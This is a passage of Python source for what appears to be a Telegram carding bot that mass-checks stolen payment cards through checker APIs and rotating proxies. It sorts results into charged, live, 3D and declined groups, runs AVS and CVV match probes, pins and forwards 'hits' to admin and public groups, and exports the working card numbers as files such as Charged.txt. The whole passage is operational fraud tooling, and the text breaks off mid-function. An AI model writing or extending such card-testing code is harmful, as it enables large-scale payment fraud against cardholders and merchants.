    final_results = [r for c, r in results.items() if is_final(r, attempts_map.get(c, 1))]
    return {
        "resolved": len(final_results),
        "charged":  sum(1 for r in final_results if r.get("category") == "CHARGED"),
        "live":     sum(1 for r in final_results if r.get("category") == "LIVE"),
        "3d":       sum(1 for r in final_results if r.get("category") == "3D"),
        "declined": sum(1 for r in final_results if r.get("category") == "DECLINED"),
        "verified_declined": sum(1 for r in final_results
                                 if r.get("category") == "DECLINED" and price_is_resolved(r.get("price"))),
        "unknown_price":     sum(1 for r in final_results
                                 if r.get("category") == "DECLINED" and not price_is_resolved(r.get("price"))),
        "error":    sum(1 for r in final_results if r.get("category") == "ERROR"),
    }

def status_text(session: dict, status: str = "Processing") -> str:
    total = len(session.get("cards", []))
    c = _count_final(session); resolved = c["resolved"]
    pct = int(resolved / total * 100) if total else 0
    elapsed = int(time.time() - session.get("start", time.time()))
    filled = int(resolved / total * 20) if total else 0
    filled = max(0, min(20, filled))
    bar = "━" * filled + "░" * (20 - filled)

    eta = ""
    if status == "Processing" and resolved > 0 and elapsed > 0 and resolved < total:
        rate = resolved / elapsed
        if rate > 0:
            eta_sec = int((total - resolved) / rate)
            eta = f" · ETA {human_duration(eta_sec)}"

    if status == "Processing": header = f"⚙ <b>Processing · {pct}%</b>"
    elif status == "Stopped": header = f"⚠ <b>Stopped · {pct}%</b>"
    else: header = f"✓ <b>Completed · {pct}%</b>"

    cat_line = f"💎 {c['charged']}  ✅ {c['live']}  ⛨ {c['3d']}  ❌ {c['declined']}"
    if c["error"] > 0: cat_line += f"  ⚠️ {c['error']}"

    return (f"{header}\n<code>{bar}</code>\n"
            f"<b>{resolved:,} / {total:,}</b> resolved\n"
            f"{cat_line}\n"
            f"🕐 {human_duration(elapsed)}{eta}")

def status_kb(session: dict) -> InlineKeyboardMarkup:
    c = _count_final(session)
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text=f"👁 All ({c['resolved']})", callback_data="sess_all")],
        [InlineKeyboardButton(text=f"💎 Charged ({c['charged']})", callback_data="sess_charged"),
         InlineKeyboardButton(text=f"✅ Approved ({c['charged'] + c['live']})", callback_data="sess_approved")],
        [InlineKeyboardButton(text="⏹ Stop Session", callback_data="sess_stop")],
    ])

def card_status_text(r: dict) -> str:
    cat = r["category"]
    if cat == "CHARGED": head = "💎 <b>Hit Detected</b>"
    elif cat == "LIVE": head = "✅ <b>Live Card</b>"
    elif cat == "3D": head = "⛨ <b>3D Card</b>"
    else: head = "❌ <b>Declined</b>"

    if r["price"] == "?" or not r["price"]: price_line = "N/A"
    elif r.get("currency"): price_line = f"${r['price']} {r['currency']}"
    else: price_line = f"${r['price']}"

    quote = (f"BIN → {r.get('bin') or 'N/A'}\n"
             f"Bank → {r.get('bank') or 'N/A'}\n"
             f"Brand → {r.get('brand') or 'N/A'}\n"
             f"Country → {r.get('country') or 'N/A'}\n"
             f"Time → {r.get('time', 0)}s\n"
             f"Proxy → {proxy_display(r.get('proxy', ''))}")
    return (f"{head}\n━━━━━━━━━━━━━━━━━━━━━\n"
            f"💳 <code>{r['card']}</code>\n"
            f"📄 Response → <b>{r['response']}</b>\n"
            f"⚡ Gateway → <b>{r['gateway']} • {price_line}</b>\n"
            f"<blockquote>{quote}</blockquote>\n"
            f"━━━━━━━━━━━━━━━━━━━━━\n"
            f"🔍 By → Not found | 💎 Dev → Not found")

def avs_card_text(r: dict) -> str:
    cat = r.get("category", "UNKNOWN")
    if cat == "HIT": head = "💎 <b>AVS Full Match</b>"
    elif cat == "PARTIAL": head = "⚡ <b>AVS Partial Match</b>"
    elif cat == "APPROVED": head = "✅ <b>Approved</b>"
    elif cat == "MISS": head = "❌ <b>AVS No Match</b>"
    else: head = "⚠️ <b>AVS Unknown</b>"

    avs = r.get("avs", "U"); cvv = r.get("cvv", "U")
    avs_lbl = {"Y": "Street + Zip ✓", "M": "Street only", "Z": "Zip only",
               "A": "Street only", "N": "No match ✗", "U": "Unchecked",
               "S": "Not supported", "R": "Retry", "P": "Not processed"}.get(avs, avs)
    cvv_lbl = {"M": "CVV match ✓", "N": "CVV no match ✗", "P": "Not processed",
               "U": "Unchecked", "S": "Not on file"}.get(cvv, cvv)

    quote = (f"AVS → <b>{avs}</b> · {avs_lbl}\n"
             f"CVV → <b>{cvv}</b> · {cvv_lbl}\n"
             f"Gate → {r.get('gateway', 'Stripe Auth')}\n"
             f"Raw → {r.get('message', '') or r.get('response', '')}\n"
             f"Time → {r.get('time', 0)}s | Proxy → {proxy_display(r.get('proxy', ''))}")
    return (f"{head}\n━━━━━━━━━━━━━━━━━━━━━\n"
            f"💳 <code>{r['card']}</code>\n"
            f"<blockquote>{quote}</blockquote>\n"
            f"━━━━━━━━━━━━━━━━━━━━━\n"
            f"🔍 By → Not found | 💎 Dev → Not found")

def summary_text(session: dict, stopped: bool = False) -> str:
    c = _count_final(session)
    total = len(session.get("results", {}))
    elapsed = int(time.time() - session.get("start", time.time()))
    header = "⚠ <b>Session Stopped</b>" if stopped else "✓ <b>Session Complete</b>"
    lines = [header, "━━━━━━━━━━━━━━━━━━━━━",
             f"📊 Cards → <b>{total:,}</b>",
             f"💎 Hit Detected → <b>{c['charged']}</b>",
             f"✅ Live Card → <b>{c['live']}</b>",
             f"⛨ 3D Card → <b>{c['3d']}</b>",
             f"❌ Verified Declined → <b>{c['verified_declined']}</b>",
             f"❓ Unknown Price → <b>{c['unknown_price']}</b>"]
    if c["error"] > 0: lines.append(f"⚠️ Errors → <b>{c['error']}</b>")
    retried = sum(1 for a in session.get("attempt_map", {}).values() if a > 1)
    lines.append(f"🔄 Retried → <b>{retried}</b>")
    if stopped:
        remaining = len(session.get("cards", [])) - len(session.get("results", {}))
        if remaining > 0:
            lines.append(f"⏸ Remaining → <b>{remaining}</b>")
    lines.append("━━━━━━━━━━━━━━━━━━━━━")
    lines.append(f"🕐 Time → <b>{human_duration(elapsed)}</b>")
    return "\n".join(lines)

def proxy_report_text(alive: int, dead: int, ok: bool) -> str:
    action = "✅ All healthy" if ok else "⚠️ Some dead"
    return (f"🛡️ <b>Proxy Preflight</b>\n━━━━━━━━━━━━━━━━━━━━━\n"
            f"<blockquote>✅ Alive → <b>{alive}</b>\n❌ Dead → <b>{dead}</b>\n"
            f"Action → {action}</blockquote>")

# ═══════════════════════════════════════════════════════════════
# SESSION FILES — split into Charged / Insufficient / 3D /
#   Verified_declined / (?)Price_cc / Errors / Remaining
# ═══════════════════════════════════════════════════════════════
def fmt_price_part(r: dict) -> str:
    price = str(r.get("price", "?") or "?").strip()
    cur = str(r.get("currency", "") or "").strip()
    if not price_is_resolved(price): return f"? {cur}".strip() if cur else "?"
    return f"{price} {cur}".strip()

def fmt_card_line(r: dict, attempts: int = 1) -> str:
    card = r["card"]; resp = r["response"] or "NO_RESPONSE"
    gateway = r["gateway"] or "Unknown"; price_part = fmt_price_part(r)
    suffix = ""
    cat = r.get("category")
    if attempts > 1 and (r.get("error") or cat in ("CHARGED", "LIVE", "3D", "ERROR")):
        suffix = f" (try {attempts})"
    return f"{card} → {resp} • {price_part} | Gtw: {gateway}{suffix}"

def _file_key_for(r: dict) -> str:
    cat = r.get("category")
    if cat == "CHARGED": return "charged"
    if cat == "LIVE": return "insufficient"
    if cat == "3D": return "3d"
    if cat == "ERROR" or r.get("error"): return "error"
    if cat == "DECLINED":
        return "verified_declined" if price_is_resolved(r.get("price")) else "unknown_price"
    return "error"

def build_sub_file(session: dict, key: str) -> str:
    results = [r for r in session.get("results", {}).values() if _file_key_for(r) == key]
    if not results: return ""
    return "\n".join(r["card"] for r in results) + "\n"

def build_remaining_file(session: dict) -> str:
    results_cards = set(session.get("results", {}).keys())
    remaining = [c for c in session.get("cards", []) if c not in results_cards]
    if not remaining: return ""
    return "\n".join(remaining) + "\n"

def build_session_file(session: dict) -> str:
    sid = session["sid"]; results = list(session.get("results", {}).values())
    c = _count_final(session); attempts_map = session.get("attempt_map", {})
    retried = sum(1 for a in attempts_map.values() if a > 1)
    unresolved = sum(1 for card, r in session.get("results", {}).items()
                     if needs_retry(r, attempts_map.get(card, 1)))
    lines = [f"SESSION_{sid} CARDS", "USER: Not found",
             f"STATS: {c['charged']} charged, {c['live']} live, {c['3d']} 3d, "
             f"{c['verified_declined']} verified-declined, {c['unknown_price']} unknown-price, "
             f"{c['error']} errors",
             f"RETRIED: {retried} | UNRESOLVED: {unresolved}",
             "=" * 50, ""]
    sections = [
        ("charged", "💎 HIT DETECTED", "=" * 40),
        ("insufficient", "✅ LIVE CARD", "=" * 40),
        ("3d", "⛨ 3D CARD", "=" * 40),
        ("verified_declined", "❌ VERIFIED DECLINED (priced)", "=" * 40),
        ("unknown_price", "❓ UNKNOWN PRICE (?)", "=" * 40),
        ("error", "⚠️ ERRORS", "=" * 40),
    ]
    for key, header, sep in sections:
        group = [(r, attempts_map.get(r["card"], 1)) for r in results
                 if _file_key_for(r) == key]
        if not group: continue
        lines.append(header); lines.append(sep)
        for r, att in group:
            lines.append(fmt_card_line(r, att))
        lines.append("")
    return "\n".join(lines)

def save_last_session(session: dict):
    uid = session["user_id"]
    files = {
        f"SESSION_{session['sid']}_CARDS.txt": build_session_file(session),
        "Charged.txt": build_sub_file(session, "charged"),
        "Insufficient.txt": build_sub_file(session, "insufficient"),
        "3D.txt": build_sub_file(session, "3d"),
        "Verified_declined.txt": build_sub_file(session, "verified_declined"),
        "(?)Price_cc.txt": build_sub_file(session, "unknown_price"),
        "Errors.txt": build_sub_file(session, "error"),
    }
    if session.get("cancel"):
        rem = build_remaining_file(session)
        if rem: files["remaining.txt"] = rem

    hits = [{"card": r["card"], "response": r["response"], "price": r["price"],
             "currency": r["currency"], "gateway": r["gateway"], "time": r.get("time", 0)}
            for r in session["results"].values() if r.get("category") == "CHARGED"]
    LAST_SESSIONS[uid] = {"sid": session["sid"], "files": files, "hits": hits,
                          "stats": _count_final(session), "total": len(session["results"]),
                          "completed_at": time.time()}

def update_user_stats(uid: int, session: dict):
    c = _count_final(session)
    stats = STATE["user_stats"].setdefault(str(uid), {
        "sessions": 0, "total_cards": 0, "total_hits": 0,
        "total_live": 0, "total_3d": 0, "best_session_hits": 0, "last_at": 0,
    })
    stats["sessions"] += 1; stats["total_cards"] += len(session["results"])
    stats["total_hits"] += c["charged"]; stats["total_live"] += c["live"]
    stats["total_3d"] += c["3d"]
    if c["charged"] > stats["best_session_hits"]: stats["best_session_hits"] = c["charged"]
    stats["last_at"] = int(time.time()); save_state()

def update_avs_user_stats(uid: int, hits: int, partial: int, total: int):
    stats = STATE["avs_user_stats"].setdefault(str(uid), {
        "sessions": 0, "total": 0, "hits": 0, "partial": 0, "last_at": 0,
    })
    stats["sessions"] += 1; stats["total"] += total
    stats["hits"] += hits; stats["partial"] += partial
    stats["last_at"] = int(time.time()); save_state()

# ═══════════════════════════════════════════════════════════════
# HTTP SESSIONS (multi-session for speed)
# ═══════════════════════════════════════════════════════════════
def make_http_sessions() -> list[aiohttp.ClientSession]:
    connector_limit = max(CONCURRENCY, RETRY_CONCURRENCY, AVS_CONCURRENCY) + 50
    return [
        aiohttp.ClientSession(
            connector=aiohttp.TCPConnector(
                limit=connector_limit,
                limit_per_host=0,
                ttl_dns_cache=300,
                enable_cleanup_closed=True,
            ),
            timeout=aiohttp.ClientTimeout(total=max(API_TIMEOUT, AVS_TIMEOUT) + 5),
        )
        for _ in range(NUM_HTTP_SESSIONS)
    ]

# ═══════════════════════════════════════════════════════════════
# CARD PROCESSOR (worker-pool style — no per-task semaphore)
# ═══════════════════════════════════════════════════════════════
async def process_one(http, session, card, bot, chat_id, attempt_map, round_num):
    if session.get("cancel"): return
    proxies = get_user_alive_proxies(session["user_id"])
    if not proxies:
        session["cancel"] = True; return
    attempt_map[card] = attempt_map.get(card, 0) + 1
    attempt_num = attempt_map[card]
    prev = session["results"].get(card); last_proxy = prev.get("proxy") if prev else None
    proxy = pick_proxy(proxies, exclude=last_proxy)
    if not proxy: return

    r = await call_api(http, card, proxy, attempt_number=attempt_num, session=session)
    if not r: return
    r["attempts"] = attempt_num
    session["results"][card] = r
    update_proxy_stat(proxy, r)

    if session.get("cancel"): return

    # Notify hits immediately
    if r["category"] in ("CHARGED", "LIVE", "3D") and price_is_resolved(r.get("price")):
        try:
            r = await enrich_with_bin(r)
            session["results"][card] = r
            msg = await bot.send_message(chat_id=chat_id, text=card_status_text(r),
                                         parse_mode=ParseMode.HTML)
            if r["category"] == "CHARGED":
                try: await bot.pin_chat_message(chat_id, msg.message_id, disable_notification=True)
                except Exception: pass
                gc = STATE.get("admin_gc")
                if gc:
                    try: await bot.copy_message(int(gc), chat_id, msg.message_id)
                    except Exception: pass
            await send_public_gc_hit(bot, r)
        except Exception: log.exception("notify failed")

async def _status_updater(session: dict, bot: Bot):
    """Background task — edits status every 2s while session alive."""
    try:
        while session.get("running") and not session.get("cancel"):
            await asyncio.sleep(2)
            if not session.get("running") or session.get("cancel"):
                break
            try:
                text = status_text(session, "Processing")
                if session.get("last_text") != text:
                    session["last_text"] = text
                    await bot.edit_message_text(
                        chat_id=session["chat_id"],
                        message_id=session["status_msg_id"],
                        text=text, reply_markup=status_kb(session),
                        parse_mode=ParseMode.HTML,
                    )
            except Exception:
                pass
    except asyncio.CancelledError:
        pass

async def run_worker_pool(http_sessions, session, cards, concurrency,
                           bot, chat_id, attempt_map, round_num):
    """N workers pull from a queue — concurrency = worker count."""
    queue = asyncio.Queue()
    for c in cards:
        queue.put_nowait(c)

    async def worker(idx):
        http = http_sessions[idx % len(http_sessions)]
        while True:
            if session.get("cancel"): return
            try:
                card = queue.get_nowait()
            except asyncio.QueueEmpty:
                return
            try:
                await process_one(http, session, card, bot, chat_id, attempt_map, round_num)
            except Exception:
                log.debug(f"worker {idx} error", exc_info=True)
            finally:
                queue.task_done()

    workers = [worker(i) for i in range(min(concurrency, len(cards) + 5))]
    await asyncio.gather(*workers, return_exceptions=True)

async def run_mass_check(bot: Bot, user_id: int, chat_id: int, cards: list[str], reply_to: Message):
    session = SESSIONS.get(user_id)
    if not session or not session.get("running"):
        log.warning(f"run_mass_check: no pre-lock for {user_id}"); return
    session.update({"cards": cards, "results": {}, "chat_id": chat_id, "user_id": user_id,
                    "start": time.time(), "sid": gen_session_id(),
                    "last_update": 0, "last_text": None, "round": 0,
                    "purged_this_session": 0, "attempt_map": {c: 0 for c in cards}})

    try:
        proxies = get_user_alive_proxies(user_id)
        if not proxies:
            await reply_to.reply("❌ No personal proxies. Add via /proxy first."); return
        if not STATE.get("apis"):
            await reply_to.reply("❌ No APIs configured."); return

        for p in proxies:
            stats = STATE["proxy_stats"].setdefault(p, {
                "total": 0, "unknown": 0, "error": 0, "good": 0, "hits": 0, "consec_error": 0,
            })
            stats["consec_error"] = 0
        save_state()

        status_msg = await reply_to.reply(text=status_text(session, "Processing"),
                                          reply_markup=status_kb(session),
                                          parse_mode=ParseMode.HTML)
        session["status_msg_id"] = status_msg.message_id
        attempt_map = session["attempt_map"]

        # Background status updater
        updater = asyncio.create_task(_status_updater(session, bot))

        http_sessions = make_http_sessions()
        try:
            pending = list(cards); round_idx = 0
            while pending and round_idx < MAX_ROUNDS:
                if session.get("cancel"): break
                if time.time() - session["start"] > MAX_SESSION_SEC: break
                session["round"] = round_idx
                conc = CONCURRENCY if round_idx == 0 else RETRY_CONCURRENCY

                log.info(f"=== ROUND {round_idx} — {len(pending)} cards (conc={conc}) ===")

                await run_worker_pool(http_sessions, session, pending, conc,
                                       bot, chat_id, attempt_map, round_idx)

                if session.get("cancel"): break

                removed = purge_dead_proxies(user_id)
                if removed: session["purged_this_session"] += len(removed)
                if not get_user_alive_proxies(user_id):
                    await bot.send_message(chat_id, "⚠️ All your proxies purged — aborting."); break

                round_results = [session["results"].get(c, {}) for c in pending]
                err_count = sum(1 for r in round_results if r.get("error"))
                if (round_idx == 0 and len(pending) > 3
                        and err_count >= len(pending) * BAD_API_ERROR_RATE):
                    await bot.send_message(chat_id, f"⚠️ Aborted — {err_count}/{len(pending)} API errors.")
                    break

                next_pending = [c for c in pending
                                if needs_retry(session["results"].get(c), attempt_map.get(c, 0))]
                if not next_pending: break
                pending = next_pending; round_idx += 1
                if round_idx > 0: await asyncio.sleep(RETRY_DELAY)
        finally:
            for s in http_sessions:
                try: await s.close()
                except Exception: pass

        if updater and not updater.done():
            updater.cancel()
            try: await updater
            except Exception: pass

    finally:
        session["running"] = False
        stopped = bool(session.get("cancel"))
        try:
            final_status = "Stopped" if stopped else "Completed"
            completed_text = status_text(session, final_status)
            try:
                await bot.edit_message_text(
                    chat_id=chat_id, message_id=session["status_msg_id"],
                    text=completed_text, reply_markup=status_kb(session),
                    parse_mode=ParseMode.HTML)
            except Exception:
                try:
                    await bot.send_message(chat_id, completed_text,
                                           reply_markup=status_kb(session),
                                           parse_mode=ParseMode.HTML)
                except Exception: pass

            if session.get("results") or stopped:
                try:
                    await bot.send_message(chat_id, summary_text(session, stopped=stopped),
                                           parse_mode=ParseMode.HTML)
                except Exception: pass
                save_last_session(session); update_user_stats(user_id, session)
                await finalize_session(bot, session, stopped=stopped)
                if session.get("purged_this_session", 0) > 0:
                    alive_now = len(get_user_alive_proxies(user_id))
                    await bot.send_message(
                        chat_id,
                        f"🧹 {session['purged_this_session']} dead proxies purged · "
                        f"{alive_now} alive")
        except Exception: log.exception("completion failed")

async def finalize_session(bot: Bot, session: dict, stopped: bool = False):
    chat_id = session["chat_id"]; sid = session["sid"]

    # Overview
    body = build_session_file(session).encode("utf-8")
    await bot.send_document(chat_id=chat_id,
                            document=BufferedInputFile(body, filename=f"SESSION_{sid}_CARDS.txt"),
                            caption="📄 Session overview", parse_mode=ParseMode.HTML)

    # Sub-files
    files_spec = [
        ("Charged.txt", "charged", "💼"),
        ("Insufficient.txt", "insufficient", "📥"),
        ("3D.txt", "3d", "🔐"),
        ("Verified_declined.txt", "verified_declined", "❌"),
        ("(?)Price_cc.txt", "unknown_price", "❓"),
        ("Errors.txt", "error", "⚠️"),
    ]
    for name, key, emoji in files_spec:
        content = build_sub_file(session, key)
        count = len([r for r in session["results"].values() if _file_key_for(r) == key])
        if count == 0:
            if key in ("3d", "error"): continue
            # For Charged/Insufficient/Verified/?-price: skip if zero to save messages
            if key in ("charged", "insufficient", "verified_declined", "unknown_price"):
                continue
        await bot.send_document(chat_id=chat_id,
                                document=BufferedInputFile(content.encode("utf-8"), filename=name),
                                caption=f"{emoji} <code>{name}</code> → <b>{count}</b>",
                                parse_mode=ParseMode.HTML)

    # Remaining on stop
    if stopped:
        remaining = build_remaining_file(session)
        if remaining.strip():
            count = len([c for c in session.get("cards", [])
                         if c not in session.get("results", {})])
            await bot.send_document(
                chat_id=chat_id,
                document=BufferedInputFile(remaining.encode("utf-8"), filename="remaining.txt"),
                caption=f"⏸ <code>remaining.txt</code> → <b>{count}</b> unprocessed",
                parse_mode=ParseMode.HTML,
            )

# ═══════════════════════════════════════════════════════════════
# AVS CHECKER (also worker-pool)
# ═══════════════════════════════════════════════════════════════
async def process_avs_one(http, avs_session, card, bot, chat_id, attempt_map):
    if avs_session.get("cancel"): return
    proxies = get_user_alive_proxies(avs_session["user_id"])
    if not proxies: avs_session["cancel"] = True; return
    attempt_map[card] = attempt_map.get(card, 0) + 1
    prev = avs_session["results"].get(card); last_proxy = prev.get("proxy") if prev else None
    proxy = pick_proxy(proxies, exclude=last_proxy)
    if not proxy: return

    r = await call_avs_api(http, card, proxy)
    if not r: return
    avs_session["results"][card] = r
    if avs_session.get("cancel"): return

    if r.get("category") in ("HIT", "PARTIAL"):
        try:
            msg = await bot.send_message(chat_id=chat_id, text=avs_card_text(r),
                                         parse_mode=ParseMode.HTML)
            if r.get("category") == "HIT":
                try: await bot.pin_chat_message(chat_id, msg.message_id, disable_notification=True)
                except Exception: pass
        except Exception: log.exception("avs notify failed")

async def _avs_status_updater(avs_session: dict, bot: Bot):
    try:
        while avs_session.get("running") and not avs_session.get("cancel"):
            await asyncio.sleep(2)
            if not avs_session.get("running") or avs_session.get("cancel"): break
            try:
                text = avs_status_text(avs_session)
                if avs_session.get("last_text") != text:
                    avs_session["last_text"] = text
                    await bot.edit_message_text(
                        chat_id=avs_session["chat_id"],
                        message_id=avs_session["status_msg_id"],
                        text=text, reply_markup=avs_status_kb(avs_session),
                        parse_mode=ParseMode.HTML,
                    )
            except Exception: pass
    except asyncio.CancelledError: pass

async def run_avs_worker_pool(http_sessions, avs_session, cards, concurrency,
                               bot, chat_id, attempt_map):
    queue = asyncio.Queue()
    for c in cards: queue.put_nowait(c)

    async def worker(idx):
        http = http_sessions[idx % len(http_sessions)]
        while True:
            if avs_session.get("cancel"): return
            try: card = queue.get_nowait()
            except asyncio.QueueEmpty: return
            try:
                await process_avs_one(http, avs_session, card, bot, chat_id, attempt_map)
            except Exception:
                log.debug(f"avs worker {idx} err", exc_info=True)
            finally:
                queue.task_done()

    workers = [worker(i) for i in range(min(concurrency, len(cards) + 5))]
    await asyncio.gather(*workers, return_exceptions=True)

def avs_count_final(avs_session: dict) -> dict:
    results = avs_session.get("results", {})
    attempts_map = avs_session.get("attempt_map", {})
    final_results = [r for c, r in results.items()
                     if not avs_needs_retry(r, attempts_map.get(c, 1))]
    return {
        "resolved": len(final_results),
        "hit":     sum(1 for r in final_results if r.get("category") == "HIT"),
        "partial": sum(1 for r in final_results if r.get("category") == "PARTIAL"),
        "miss":    sum(1 for r in final_results if r.get("category") == "MISS"),
        "approved": sum(1 for r in final_results if r.get("category") == "APPROVED"),
        "unknown": sum(1 for r in final_results if r.get("category") == "UNKNOWN"),
        "error":   sum(1 for r in final_results if r.get("error")),
    }

def avs_status_text(avs_session: dict) -> str:
    total = len(avs_session.get("cards", []))
    c = avs_count_final(avs_session); resolved = c["resolved"]
    pct = int(resolved / total * 100) if total else 0
    elapsed = int(time.time() - avs_session.get("start", time.time()))
    filled = int(resolved / total * 20) if total else 0
    filled = max(0, min(20, filled))
    bar = "━" * filled + "░" * (20 - filled)
    return (f"⚙ <b>AVS · {pct}%</b>\n<code>{bar}</code>\n"
            f"<b>{resolved:,} / {total:,}</b> resolved\n"
            f"💎 {c['hit']}  ⚡ {c['partial']}  ❌ {c['miss']}\n"
            f"🕐 {human_duration(elapsed)}")

def avs_status_kb(avs_session: dict) -> InlineKeyboardMarkup:
    c = avs_count_final(avs_session)
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text=f"👁 All ({c['resolved']})", callback_data="avs_all")],
        [InlineKeyboardButton(text=f"💎 Hit ({c['hit']})", callback_data="avs_hit"),
         InlineKeyboardButton(text=f"⚡ Partial ({c['partial']})", callback_data="avs_partial")],
        [InlineKeyboardButton(text="⏹ Stop", callback_data="avs_stop")],
    ])

async def run_avs_check(bot: Bot, user_id: int, chat_id: int, cards: list[str], reply_to: Message):
    session = AVS_SESSIONS.get(user_id)
    if not session or not session.get("running"):
        log.warning(f"run_avs_check: no pre-lock for {user_id}"); return
    session.update({"cards": cards, "results": {}, "chat_id": chat_id, "user_id": user_id,
                    "start": time.time(), "last_update": 0, "last_text": None,
                    "attempt_map": {c: 0 for c in cards}})
    try:
        proxies = get_user_alive_proxies(user_id)
        if not proxies:
            await reply_to.reply("❌ No personal proxies. Add via /proxy."); return
        if not STATE.get("avs_apis"):
            await reply_to.reply("❌ No AVS APIs configured."); return

        status_msg = await reply_to.reply(text=avs_status_text(session),
                                          reply_markup=avs_status_kb(session),
                                          parse_mode=ParseMode.HTML)
        session["status_msg_id"] = status_msg.message_id
        attempt_map = session["attempt_map"]

        updater = asyncio.create_task(_avs_status_updater(session, bot))
        http_sessions = make_http_sessions()
        try:
            pending = list(cards); round_idx = 0
            while pending and round_idx < 5:
                if session.get("cancel"): break
                conc = AVS_CONCURRENCY if round_idx == 0 else AVS_CONCURRENCY // 2
                await run_avs_worker_pool(http_sessions, session, pending, conc,
                                           bot, chat_id, attempt_map)
                if session.get("cancel"): break
                next_pending = [c for c in pending
                                if avs_needs_retry(session["results"].get(c), attempt_map.get(c, 0))]
                if not next_pending: break
                pending = next_pending; round_idx += 1
                if round_idx > 0: await asyncio.sleep(0.2)
        finally:
            for s in http_sessions:
                try: await s.close()
                except Exception: pass
        if updater and not updater.done():
            updater.cancel()
            try: await updater
            except Exception: pass

    finally:
        session["running"] = False
        stopped = bool(session.get("cancel"))
        try:
            final_text = avs_status_text(session)
            try:
                await bot.edit_message_text(chat_id=chat_id, message_id=session["status_msg_id"],
                                            text=final_text, reply_markup=avs_status_kb(session),
                                            parse_mode=ParseMode.HTML)
            except Exception: pass
            if session.get("results"):
                c = avs_count_final(session)
                summary = (f"{'⚠ <b>Stopped</b>' if stopped else '✓ <b>AVS Complete</b>'}\n"
                           f"━━━━━━━━━━━━━━━━━━━━━\n"
                           f"📊 Cards → <b>{len(session['results']):,}</b>\n"
                           f"💎 Hit → <b>{c['hit']}</b>\n"
                           f"⚡ Partial → <b>{c['partial']}</b>\n"
                           f"❌ Miss → <b>{c['miss']}</b>\n"
                           f"⚠️ Unknown → <b>{c['unknown']}</b>")
                await bot.send_message(chat_id, summary, parse_mode=ParseMode.HTML)
                update_avs_user_stats(user_id, c["hit"], c["partial"], len(session["results"]))
                await finalize_avs(bot, session)
        except Exception: log.exception("avs completion failed")

async def finalize_avs(bot: Bot, session: dict):
    chat_id = session["chat_id"]
    lines = ["AVS RESULTS", "USER: Not found", "=" * 40, ""]
    cats = [("HIT", "💎 HIT", "=" * 40), ("PARTIAL", "⚡ PARTIAL", "=" * 40),
            ("APPROVED", "✅ APPROVED", "=" * 40), ("MISS", "❌ MISS", "=" * 40),
            ("UNKNOWN", "⚠️ UNKNOWN", "=" * 40)]
    for cat, header, sep in cats:
        group = [r for r in session["results"].values() if r.get("category") == cat]
        if not group: continue
        lines.append(header); lines.append(sep)
        for r in group:
            lines.append(f"{r['card']} → AVS:{r.get('avs','U')} CVV:{r.get('cvv','U')} | {r.get('response','')}")
        lines.append("")
    content = "\n".join(lines).encode("utf-8")
    await bot.send_document(chat_id=chat_id,
                            document=BufferedInputFile(content, filename=f"AVS_{int(time.time())}.txt"),
                            caption="📄 AVS results", parse_mode=ParseMode.HTML)

# ═══════════════════════════════════════════════════════════════
# FEEDBACK
# ═══════════════════════════════════════════════════════════════
async def handle_feedback(bot: Bot, m: Message):
    uid = m.from_user.id; username = m.from_user.username or f"user_{uid}"
    text = ""; image_file_id = None

    if m.reply_to_message and m.reply_to_message.photo:
        image_file_id = m.reply_to_message.photo[-1].file_id
        args = m.text.split(maxsplit=1); text = args[1].strip() if len(args) > 1 else ""
    elif m.reply_to_message:
        args = m.text.split(maxsplit=1)
        text = args[1].strip() if len(args) > 1 else (m.reply_to_message.text or m.reply_to_message.caption or "")
    else:
        args = m.text.split(maxsplit=1); text = args[1].strip() if len(args) > 1 else ""

    if not text and not image_file_id:
        await m.reply("Usage: /fb &lt;message&gt; or reply to image with /fb"); return

    STATE["feedback_counter"] += 1
    fb = {"id": STATE["feedback_counter"], "uid": uid, "username": username,
          "text": text, "image": image_file_id, "ts": int(time.time())}
    STATE["feedback_pending"].append(fb); save_state()

    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="✅ Approve", callback_data=f"fb_approve_{fb['id']}"),
         InlineKeyboardButton(text="❌ Reject", callback_data=f"fb_reject_{fb['id']}")]])
    header = f"📩 <b>New Feedback</b> #{fb['id']}\nFrom → @{username}\n\n{text or '(image only)'}"
    try:
        if image_file_id:
            await bot.send_photo(ADMIN_ID, photo=image_file_id, caption=header,
                                 reply_markup=kb, parse_mode=ParseMode.HTML)
        else:
            await bot.send_message(ADMIN_ID, header, reply_markup=kb, parse_mode=ParseMode.HTML)
    except Exception: log.exception("feedback admin notify failed")
    await m.reply(f"✅ Feedback #{fb['id']} submitted for review.")

async def admin_review_fb(c: CallbackQuery, approve: bool):
    if not is_admin(c.from_user.id):
        await c.answer("Not admin.", show_alert=True); return
    fb_id = int(c.data.split("_")[-1])
    fb = next((f for f in STATE["feedback_pending"] if f["id"] == fb_id), None)
    if not fb: await c.answer("Feedback not found."); return

    if approve:
        gc = STATE.get("public_gc")
        if not gc: await c.answer("Public GC not set.", show_alert=True); return
        header = (f"{fancy_header('FEEDBACK')} ➺ ✅\n"
                  f"{fancy('From')} ➺ {fancy(fb['username'])}\n")
        try:
            if fb["image"]:
                cap = header + (f"\n{fb['text']}" if fb["text"] else "")
                await bot.send_photo(int(gc), photo=fb["image"], caption=cap, parse_mode=ParseMode.HTML)
            else:
                await bot.send_message(int(gc), header + f"\n{fb['text']}", parse_mode=ParseMode.HTML)
            await c.answer("Approved and sent to public GC.")
        except Exception as e:
            log.exception("fb approve send failed"); await c.answer(f"Failed: {e}")
    else: await c.answer("Rejected.")
    STATE["feedback_pending"] = [f for f in STATE["feedback_pending"] if f["id"] != fb_id]
    save_state()
    try: await c.message.edit_reply_markup(reply_markup=None)
    except Exception: pass

# ═══════════════════════════════════════════════════════════════
# BROADCAST
# ═══════════════════════════════════════════════════════════════
async def run_broadcast(bot: Bot, m: Message):
    if not is_admin(m.from_user.id): return
    text = ""; image_file_id = None
    if m.reply_to_message and m.reply_to_message.photo:
        image_file_id = m.reply_to_message.photo[-1].file_id
        args = m.text.split(maxsplit=1); text = args[1].strip() if len(args) > 1 else ""
    elif len(m.text.split(maxsplit=1)) > 1:
        args = m.text.split(maxsplit=1); text = args[1].strip()
    else:
        await m.reply("Usage: /bc &lt;text&gt; or reply to image with /bc &lt;caption&gt;"); return

    users = list(STATE["users"].keys())
    if not users: await m.reply("No users."); return
    await m.reply(f"📢 Broadcasting to {len(users)} users...")
    success = 0; fail = 0
    for uid_str in users:
        try:
            uid = int(uid_str)
            if image_file_id:
